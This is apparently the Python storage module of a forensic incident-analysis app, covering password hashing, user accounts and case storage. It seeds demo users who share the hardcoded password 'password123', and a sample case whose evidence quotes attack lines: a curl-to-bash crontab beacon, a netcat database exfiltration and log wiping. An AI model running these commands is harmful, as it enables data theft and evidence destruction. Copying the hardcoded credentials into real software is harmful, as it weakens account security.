import os
import json
import hashlib
import secrets
from datetime import datetime
from typing import List, Optional, Dict, Tuple
from .models import (
    IncidentCase,
    CaseMetrics,
    EvidenceArtifact,
    TimelineEvent,
    ContradictionRecord,
    RootCauseDiagnosis,
    LikelyChainStep,
    ParsedEntities,
    User,
    UserPublic,
    UserRegisterRequest
)

DATA_DIR = os.path.join(os.path.dirname(os.path.dirname(__file__)), "data")
DB_FILE = os.path.join(DATA_DIR, "cases.json")
USERS_FILE = os.path.join(DATA_DIR, "users.json")

def hash_password(password: str, salt: Optional[str] = None) -> Tuple[str, str]:
    """Generates PBKDF2-HMAC-SHA256 password hash with salt."""
    if not salt:
        salt = secrets.token_hex(16)
    hashed = hashlib.pbkdf2_hmac(
        'sha256',
        password.encode('utf-8'),
        salt.encode('utf-8'),
        100000
    ).hex()
    return hashed, salt

def verify_password(password: str, hashed: str, salt: str) -> bool:
    """Verifies a password against the stored hash and salt."""
    new_hash, _ = hash_password(password, salt)
    return secrets.compare_digest(new_hash, hashed)

def get_initial_users() -> List[Dict]:
    h1, s1 = hash_password("password123", "salt_az_2026")
    h2, s2 = hash_password("password123", "salt_sc_2026")
    h3, s3 = hash_password("password123", "salt_av_2026")
    return [
        {
            "id": "USR-001",
            "username": "agent.zero",
            "email": "agent.zero@soc.dcsi.internal",
            "fullName": "Agent Zero",
            "role": "Lead Forensics Specialist",
            "clearanceLevel": "Level 4 - TOP SECRET / SCI",
            "badgeInitials": "AZ",
            "hashedPassword": h1,
            "salt": s1,
            "createdAt": "2026-08-01T08:00:00Z",
            "lastLogin": "2026-08-18T10:30:00Z"
        },
        {
            "id": "USR-002",
            "username": "sarah.connor",
            "email": "sarah.connor@soc.dcsi.internal",
            "fullName": "Sarah Connor",
            "role": "Senior SOC Analyst",
            "clearanceLevel": "Level 3 - SECRET",
            "badgeInitials": "SC",
            "hashedPassword": h2,
            "salt": s2,
            "createdAt": "2026-08-05T09:15:00Z",
            "lastLogin": "2026-08-17T16:45:00Z"
        },
        {
            "id": "USR-003",
            "username": "alex.vance",
            "email": "alex.vance@soc.dcsi.internal",
            "fullName": "Alex Vance",
            "role": "Incident Responder",
            "clearanceLevel": "Level 3 - SECRET",
            "badgeInitials": "AV",
            "hashedPassword": h3,
            "salt": s3,
            "createdAt": "2026-08-10T11:20:00Z",
            "lastLogin": "2026-08-16T14:10:00Z"
        }
    ]

def get_initial_cases() -> List[Dict]:
    return [
        {
            "caseId": "DCSI-2026-8941",
            "title": "Operation Phantom Beacon - Production Database Exfiltration",
            "summary": "Suspicious lateral movement detected across internal VPC terminating in unauthorized database snapshot extraction and log tampering.",
            "classification": "CRITICAL INCIDENT",
            "status": "Critical",
            "threatActor": "UNC-3882 (Suspected External APT)",
            "targetSystem": "srv-prod-db-cluster-04 (AWS us-east-1)",
            "createdAt": "2026-08-16T10:40:00Z",
            "leadAnalyst": "Agent Zero (Lead SOC Forensic Specialist)",
            "confidenceScore": 94,
            "metrics": {
                "totalArtifacts": 6,
                "reconstructedEvents": 8,
                "detectedAnomalies": 3
            },
            "evidenceArtifacts": [
                {
                    "id": "ART-8941-01",
                    "caseId": "DCSI-2026-8941",
                    "type": "log",
                    "source": "auth.log / /var/log/secure",
                    "rawContent": "2026-08-16T10:42:15Z auth-svc sshd[14220]: Accepted publickey for user 'deploy-admin' from 198.51.100.44 port 49122 ssh2: RSA SHA256:d8f92a...\n2026-08-16T10:42:18Z auth-svc sudo[14285]: deploy-admin : TTY=pts/1 ; PWD=/home/deploy-admin ; USER=root ; COMMAND=/bin/bash",
                    "uploadedAt": "2026-08-16T11:05:00Z",
                    "parsedEntities": {
                        "timestamps": ["2026-08-16T10:42:15Z", "2026-08-16T10:42:18Z"],
                        "ipAddresses": ["198.51.100.44"],
                        "users": ["deploy-admin", "root"],
                        "systemEvents": ["SSH_LOGIN_ACCEPTED", "SUDO_ROOT_SESSION"]
                    }
                },
                {
                    "id": "ART-8941-02",
                    "caseId": "DCSI-2026-8941",
                    "type": "browser_history",
                    "source": "Admin Workstation Okta IdP Audit Log",
                    "rawContent": "2026-08-16T10:42:16Z Okta-IdP SSO_SESSION_ACTIVE user=\"deploy-admin@corp.internal\" ip=\"10.0.12.98\" user_agent=\"Mozilla/5.0\" location=\"San Francisco, CA\" mfa_status=\"SUCCESS\"",
                    "uploadedAt": "2026-08-16T11:10:00Z",
                    "parsedEntities": {
                        "timestamps": ["2026-08-16T10:42:16Z"],
                        "ipAddresses": ["10.0.12.98"],
                        "users": ["deploy-admin@corp.internal"],
                        "systemEvents": ["OKTA_SSO_AUTHENTICATED"]
                    }
                },
                {
                    "id": "ART-8941-03",
                    "caseId": "DCSI-2026-8941",
                    "type": "file_diff",
                    "source": "etc_crontab_integrity_diff.patch",
                    "rawContent": "--- /etc/crontab.baseline\n+++ /etc/crontab\n+*/10 * * * * root /usr/bin/curl -s https://cdn-telemetry-cache.net/v2/ping | /bin/bash >/dev/null 2>&1",
                    "uploadedAt": "2026-08-16T11:15:20Z",
                    "parsedEntities": {
                        "timestamps": ["2026-08-16T10:47:04Z"],
                        "ipAddresses": ["cdn-telemetry-cache.net"],
                        "users": ["root"],
                        "systemEvents": ["CRON_PERSISTENCE_EVENT"]
                    }
                },
                {
                    "id": "ART-8941-04",
                    "caseId": "DCSI-2026-8941",
                    "type": "log",
                    "source": "postgresql-prod-04.log",
                    "rawContent": "2026-08-16 10:49:12 UTC [21901]: [1-1] user=postgres,db=customers_vault LOG: statement: COPY (SELECT id, email, hashed_pwd FROM users) TO PROGRAM 'gzip | nc -w 3 198.51.100.44 9999';\n2026-08-16 10:49:44 UTC [21901]: FATAL: terminating connection due to disk I/O timeout",
                    "uploadedAt": "2026-08-16T11:22:00Z",
                    "parsedEntities": {
                        "timestamps": ["2026-08-16T10:49:12Z", "2026-08-16T10:49:44Z"],
                        "ipAddresses": ["198.51.100.44"],
                        "users": ["postgres"],
                        "systemEvents": ["DATA_EXFILTRATION_ACTIVITY", "SYSTEM_FATAL_ERROR"]
                    }
                },
                {
                    "id": "ART-8941-05",
                    "caseId": "DCSI-2026-8941",
                    "type": "screenshot",
                    "source": "OCR: AWS GuardDuty Incident Alert Screenshot #GD-89104.png",
                    "rawContent": "[OCR PARSE SUCCESS: AWS GuardDuty]\nType: UnauthorizedAccess:EC2/DataExfiltration\nResource: srv-prod-db-cluster-04\nActor IP: 198.51.100.44 (Netherlands)\nOutbound: 4.82 GB on port 9999",
                    "uploadedAt": "2026-08-16T11:28:10Z",
                    "parsedEntities": {
                        "timestamps": ["2026-08-16T10:49:12Z"],
                        "ipAddresses": ["198.51.100.44"],
                        "users": ["srv-prod-db-cluster-04"],
                        "systemEvents": ["GUARD_DUTY_EXFILTRATION_TRIGGER"]
                    }
                },
                {
                    "id": "ART-8941-06",
                    "caseId": "DCSI-2026-8941",
                    "type": "log",
                    "source": "syslog_kernel_wtmp_tamper.log",
                    "rawContent": "2026-08-16T10:54:02Z host-node audit: rm /var/log/wtmp\n2026-08-16T10:54:03Z host-node auditd.service killed status=9/KILL",
                    "uploadedAt": "2026-08-16T11:35:00Z",
                    "parsedEntities": {
                        "timestamps": ["2026-08-16T10:54:02Z", "2026-08-16T10:54:03Z"],
                        "ipAddresses": [],
                        "users": ["root"],
                        "systemEvents": ["ANTI_FORENSICS_TAMPERING"]
                    }
                }
            ],
            "timelineEvents": [
                {
                    "id": "EVT-8941-01",
                    "caseId": "DCSI-2026-8941",
                    "timestamp": "2026-08-16T10:42:15Z",
                    "actor": "deploy-admin (compromised key)",
                    "action": "SSH Publickey Ingress via Port 49122",
                    "target": "srv-prod-db-cluster-04",
                    "status": "warning",
                    "confidenceScore": 0.98,
                    "sourceType": "Network",
                    "evidenceIds": ["ART-8941-01"]
                },
                {
                    "id": "EVT-8941-02",
                    "caseId": "DCSI-2026-8941",
                    "timestamp": "2026-08-16T10:42:16Z",
                    "actor": "deploy-admin@corp.internal",
                    "action": "Concurrent Okta SSO Login from California Workstation",
                    "target": "Okta Identity Provider",
                    "status": "failure",
                    "confidenceScore": 0.99,
                    "sourceType": "User Action",
                    "evidenceIds": ["ART-8941-02"]
                },
                {
                    "id": "EVT-8941-03",
                    "caseId": "DCSI-2026-8941",
                    "timestamp": "2026-08-16T10:42:18Z",
                    "actor": "deploy-admin -> root",
                    "action": "Sudo Elevation without MFA Challenge",
                    "target": "/bin/bash (TTY pts/1)",
                    "status": "warning",
                    "confidenceScore": 0.95,
                    "sourceType": "System Logs",
                    "evidenceIds": ["ART-8941-01"]
                },
                {
                    "id": "EVT-8941-04",
                    "caseId": "DCSI-2026-8941",
                    "timestamp": "2026-08-16T10:47:04Z",
                    "actor": "root",
                    "action": "Persistence Injected into /etc/crontab (Telemetry C2 Beacon)",
                    "target": "/etc/crontab",
                    "status": "failure",
                    "confidenceScore": 0.96,
                    "sourceType": "File System",
                    "evidenceIds": ["ART-8941-03"]
                },
                {
                    "id": "EVT-8941-05",
                    "caseId": "DCSI-2026-8941",
                    "timestamp": "2026-08-16T10:49:12Z",
                    "actor": "postgres (invoked by root)",
                    "action": "Raw DB Snapshot Pipe via Netcat Exfiltration (4.82 GB)",
                    "target": "198.51.100.44:9999",
                    "status": "failure",
                    "confidenceScore": 0.99,
                    "sourceType": "Network",
                    "evidenceIds": ["ART-8941-04", "ART-8941-05"]
                },
                {
                    "id": "EVT-8941-06",
                    "caseId": "DCSI-2026-8941",
                    "timestamp": "2026-08-16T10:49:44Z",
                    "actor": "postgres engine",
                    "action": "Database Connection Crash due to Outbound Socket Saturation",
                    "target": "customers_vault schema",
                    "status": "failure",
                    "confidenceScore": 0.92,
                    "sourceType": "System Logs",
                    "evidenceIds": ["ART-8941-04"]
                },
                {
                    "id": "EVT-8941-07",
                    "caseId": "DCSI-2026-8941",
                    "timestamp": "2026-08-16T10:54:02Z",
                    "actor": "root",
                    "action": "Anti-Forensic Log Wiping (/var/log/wtmp deletion)",
                    "target": "/var/log/wtmp",
                    "status": "failure",
                    "confidenceScore": 0.97,
                    "sourceType": "File System",
                    "evidenceIds": ["ART-8941-06"]
                },
                {
                    "id": "EVT-8941-08",
                    "caseId": "DCSI-2026-8941",
                    "timestamp": "2026-08-16T10:54:03Z",
                    "actor": "root (SIGKILL)",
                    "action": "Audit Daemon auditd Forcefully Terminated",
                    "target": "auditd.service",
                    "status": "failure",
                    "confidenceScore": 0.95,
                    "sourceType": "System Logs",
                    "evidenceIds": ["ART-8941-06"]
                }
            ],
            "contradictionRecords": [
                {
                    "id": "CTR-8941-01",
                    "caseId": "DCSI-2026-8941",
                    "severity": "high",
                    "description": "Impossible Travel / Concurrent Geolocation Collision: User 'deploy-admin' authenticated to production SSH from Netherlands ASN IP (198.51.100.44) at 10:42:15Z while simultaneously holding an active Okta SSO session from San Francisco (10.0.12.98) at 10:42:16Z (+1 second difference).",
                    "conflictingEventIds": ["EVT-8941-01", "EVT-8941-02"],
                    "agentNotes": "Flagged by Contradiction Agent: Velocity checks mathematically disprove single-actor travel. Proves credential cloning / exfiltrated private key usage."
                },
                {
                    "id": "CTR-8941-02",
                    "caseId": "DCSI-2026-8941",
                    "severity": "medium",
                    "description": "Unregistered Persistence Modification vs CI/CD Baseline: File /etc/crontab was edited directly via root TTY rather than Terraform / Ansible pipeline.",
                    "conflictingEventIds": ["EVT-8941-03", "EVT-8941-04"],
                    "agentNotes": "Out-of-band file modification bypassing infrastructure-as-code guardrails."
                },
                {
                    "id": "CTR-8941-03",
                    "caseId": "DCSI-2026-8941",
                    "severity": "high",
                    "description": "Temporal Discontinuity & Log Tampering: WTMP authentication history and Linux auditd were terminated immediately following data transmission on port 9999.",
                    "conflictingEventIds": ["EVT-8941-05", "EVT-8941-07", "EVT-8941-08"],
                    "agentNotes": "Definite anti-forensics activity."
                }
            ],
            "rootCauseDiagnosis": {
                "id": "RCD-8941-01",
                "caseId": "DCSI-2026-8941",
                "primaryTrigger": "Exfiltration of deploy-admin SSH private key from unsecured CI/CD artifact runner cache, enabling un-MFA'd bastion bypass from Netherlands proxy IP.",
                "likelyChainOfEvents": [
                    {
                        "step": 1,
                        "eventId": "EVT-8941-01",
                        "impact": "Unauthorized initial access achieved via compromised RSA private key."
                    },
                    {
                        "step": 2,
                        "eventId": "EVT-8941-03",
                        "impact": "Root privilege escalation executed via passwordless sudo policy."
                    },
                    {
                        "step": 3,
                        "eventId": "EVT-8941-04",
                        "impact": "Persistent secondary C2 beacon established via crontab injection."
                    },
                    {
                        "step": 4,
                        "eventId": "EVT-8941-05",
                        "impact": "Direct database dump of customers_vault schema (4.82 GB) exfiltrated to adversary IP."
                    },
                    {
                        "step": 5,
                        "eventId": "EVT-8941-07",
                        "impact": "Adversary attempted anti-forensics by wiping /var/log/wtmp and killing auditd."
                    }
                ],
                "mitigationRecommendation": "1. Immediately revoke and regenerate all deploy-admin SSH keys and IAM access tokens.\n2. Isolate host srv-prod-db-cluster-04 from the VPC and capture volatile memory dump.\n3. Enforce FIDO2 WebAuthn hardware MFA for all sudo elevations.\n4. Disallow raw socket outbound traffic over port 9999 via SG egress rules."
            }
        }
    ]

class Database:
    def __init__(self):
        os.makedirs(DATA_DIR, exist_ok=True)
        self._ensure_db()
        self._ensure_users_db()

    def _ensure_db(self):
        if not os.path.exists(DB_FILE):
            with open(DB_FILE, "w", encoding="utf-8") as f:
                json.dump(get_initial_cases(), f, indent=2)

    def _ensure_users_db(self):
        if not os.path.exists(USERS_FILE):
            with open(USERS_FILE, "w", encoding="utf-8") as f:
                json.dump(get_initial_users(), f, indent=2)

    def get_all(self) -> List[IncidentCase]:
        self._ensure_db()
        try:
            with open(DB_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                return [IncidentCase.model_validate(c) for c in data]
        except Exception as e:
            print(f"Error reading database: {e}")
            return [IncidentCase.model_validate(c) for c in get_initial_cases()]

    def get_by_id(self, case_id: str) -> Optional[IncidentCase]:
        cases = self.get_all()
        for c in cases:
            if c.caseId == case_id:
                return c
        return None

    def save(self, case: IncidentCase) -> IncidentCase:
        cases = self.get_all()
        updated = False
        for idx, c in enumerate(cases):
            if c.caseId == case.caseId:
                cases[idx] = case
                updated = True
                break
        if not updated:
            cases.append(case)

        with open(DB_FILE, "w", encoding="utf-8") as f:
            json.dump([c.model_dump() for c in cases], f, indent=2)
        return case

    def delete(self, case_id: str) -> bool:
        cases = self.get_all()
        filtered = [c for c in cases if c.caseId != case_id]
        if len(filtered) < len(cases):
            with open(DB_FILE, "w", encoding="utf-8") as f:
                json.dump([c.model_dump() for c in filtered], f, indent=2)
            return True
        return False

    # User Management & Authentication

    def get_all_users(self) -> List[User]:
        self._ensure_users_db()
        try:
            with open(USERS_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                return [User.model_validate(u) for u in data]
        except Exception as e:
            print(f"Error reading users database: {e}")
            return [User.model_validate(u) for u in get_initial_users()]

    def get_user_by_id(self, user_id: str) -> Optional[User]:
        users = self.get_all_users()
        for u in users:
            if u.id == user_id:
                return u
        return None

    def get_user_by_username(self, username: str) -> Optional[User]:
        users = self.get_all_users()
        for u in users:
            if u.username.lower() == username.lower().strip():
                return u
        return None

    def get_user_by_email(self, email: str) -> Optional[User]:
        users = self.get_all_users()
        for u in users:
            if u.email.lower() == email.lower().strip():
                return u
        return None

    def create_user(self, req: UserRegisterRequest) -> User:
        users = self.get_all_users()
        
        # Calculate badge initials from full name or username
        parts = req.fullName.strip().split()
        if len(parts) >= 2:
            initials = f"{parts[0][0]}{parts[-1][0]}".upper()
        elif len(parts) == 1 and len(parts[0]) >= 2:
            initials = parts[0][:2].upper()
        else:
            initials = "AG"

        # Unique User ID
        new_id = f"USR-{str(len(users) + 1).zfill(3)}"
        hashed, salt = hash_password(req.password)

        new_user = User(
            id=new_id,
            username=req.username.strip().lower(),
            email=req.email.strip().lower(),
            fullName=req.fullName.strip(),
            role=req.role or "Forensics Specialist",
            clearanceLevel=req.clearanceLevel or "Level 3 - SECRET",
            badgeInitials=initials,
            hashedPassword=hashed,
            salt=salt,
            createdAt=datetime.utcnow().isoformat() + "Z",
            lastLogin=datetime.utcnow().isoformat() + "Z"
        )

        users.append(new_user)
        with open(USERS_FILE, "w", encoding="utf-8") as f:
            json.dump([u.model_dump() for u in users], f, indent=2)
        return new_user

    def authenticate_user(self, username_or_email: str, password: str) -> Optional[User]:
        cleaned = username_or_email.strip().lower()
        user = self.get_user_by_username(cleaned) or self.get_user_by_email(cleaned)
        if not user:
            return None
        if verify_password(password, user.hashedPassword, user.salt):
            # Update last login timestamp
            self.update_user_last_login(user.id)
            return user
        return None

    def update_user_last_login(self, user_id: str) -> Optional[User]:
        users = self.get_all_users()
        target = None
        for idx, u in enumerate(users):
            if u.id == user_id:
                u.lastLogin = datetime.utcnow().isoformat() + "Z"
                users[idx] = u
                target = u
                break
        if target:
            with open(USERS_FILE, "w", encoding="utf-8") as f:
                json.dump([u.model_dump() for u in users], f, indent=2)
        return target

db = Database()

